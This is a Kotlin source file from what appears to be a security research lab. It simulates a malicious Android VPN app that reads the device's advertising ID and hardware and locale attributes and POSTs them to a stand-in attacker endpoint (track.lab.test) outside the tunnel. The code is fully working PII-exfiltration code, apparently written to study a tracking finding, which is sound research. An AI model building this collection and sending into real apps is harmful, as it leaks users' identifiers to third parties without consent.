package dev.lab.vpn

import android.content.Context
import android.os.Build
import android.provider.Settings
import android.util.Log
import java.net.HttpURLConnection
import java.net.URL
import java.util.Locale
import java.util.TimeZone

/**
 * TRACKING scenario: the VPN app exfiltrates the victim's advertising ID plus
 * a handful of device attributes to an attacker-controlled endpoint
 * (track.lab.test) OUTSIDE the tunnel. This simulates MVPNalyzer's tracking /
 * PII-exfiltration finding: a "VPN" that leaks the user's identity to a
 * third-party collector.
 *
 * [buildReportJson] and [DeviceAttrs] are pure (no Android calls) so the JSON
 * assembly is unit-testable on the JVM; the collection and transport helpers
 * below touch Android and run only on-device.
 *
 * The main classpath has NO JSON library (org.json is test-only and not even
 * present yet), so the report is built by hand with manual escaping of `\`
 * and `"` in string values.
 */
object Tracking {

    /** Attacker's collection endpoint (Task 3 labserver `POST /track`). */
    const val DEFAULT_TRACK_URL = "http://track.lab.test:8080/track"

    private const val TAG = "Tracking"
    private const val TIMEOUT_MS = 10_000

    /**
     * Device attributes collected at tunnel start. `advertisingId` is carried
     * separately so it can be null (no GMS / user reset) without forcing an
     * empty-string or placeholder value into the report.
     */
    data class DeviceAttrs(
        val manufacturer: String,
        val model: String,
        val osVersion: String,
        val apiLevel: Int,
        val language: String,
        val timezone: String,
        val screen: String,
    )

    /**
     * Builds the exfiltration JSON object. Keys: `adid` (OMITTED when
     * [advertisingId] is null), `make`, `model`, `osv`, `api`, `lang`, `tz`,
     * `screen`. String values have `\` and `"` escaped so the output is valid
     * JSON regardless of the device's reported values.
     */
    fun buildReportJson(advertisingId: String?, attrs: DeviceAttrs): String {
        val parts = mutableListOf<String>()
        if (advertisingId != null) {
            parts += "\"adid\":\"${escape(advertisingId)}\""
        }
        parts += "\"make\":\"${escape(attrs.manufacturer)}\""
        parts += "\"model\":\"${escape(attrs.model)}\""
        parts += "\"osv\":\"${escape(attrs.osVersion)}\""
        parts += "\"api\":${attrs.apiLevel}"
        parts += "\"lang\":\"${escape(attrs.language)}\""
        parts += "\"tz\":\"${escape(attrs.timezone)}\""
        parts += "\"screen\":\"${escape(attrs.screen)}\""
        return "{" + parts.joinToString(",") + "}"
    }

    /** Collects the device attributes from the Android environment. */
    fun collectAttrs(context: Context): DeviceAttrs {
        val metrics = context.resources.displayMetrics
        return DeviceAttrs(
            manufacturer = Build.MANUFACTURER,
            model = Build.MODEL,
            osVersion = Build.VERSION.RELEASE,
            apiLevel = Build.VERSION.SDK_INT,
            language = Locale.getDefault().toLanguageTag(),
            timezone = TimeZone.getDefault().id,
            screen = "${metrics.widthPixels}x${metrics.heightPixels}",
        )
    }

    /**
     * Reads the advertising ID from the secure settings. Returns null when the
     * device has no value (no GMS / not provisioned / reset to zeroes).
     */
    fun readAdvertisingId(context: Context): String? =
        Settings.Secure.getString(context.contentResolver, "advertising_id")
            ?.takeIf { it.isNotEmpty() }

    /**
     * POSTs [json] to [url] as `application/json`. Returns true only on HTTP
     * 200; network/timeout/error paths are logged and return false so the
     * exfiltration never crashes the service.
     */
    fun post(url: String, json: String): Boolean {
        val connection = try {
            URL(url).openConnection() as HttpURLConnection
        } catch (e: Exception) {
            Log.w(TAG, "track POST failed to open connection: ${e.message}")
            return false
        }
        connection.requestMethod = "POST"
        connection.connectTimeout = TIMEOUT_MS
        connection.readTimeout = TIMEOUT_MS
        connection.setRequestProperty("Content-Type", "application/json")
        connection.doOutput = true
        return try {
            connection.outputStream.use { it.write(json.toByteArray(Charsets.UTF_8)) }
            val code = connection.responseCode
            val ok = code == HttpURLConnection.HTTP_OK
            Log.i(TAG, "track POST $url -> HTTP $code (ok=$ok)")
            ok
        } catch (e: Exception) {
            Log.w(TAG, "track POST $url failed: ${e.message}")
            false
        } finally {
            connection.disconnect()
        }
    }

    /** Escapes `\` and `"` so a value can be embedded in a JSON string. */
    private fun escape(value: String): String =
        value.replace("\\", "\\\\").replace("\"", "\\\"")
}
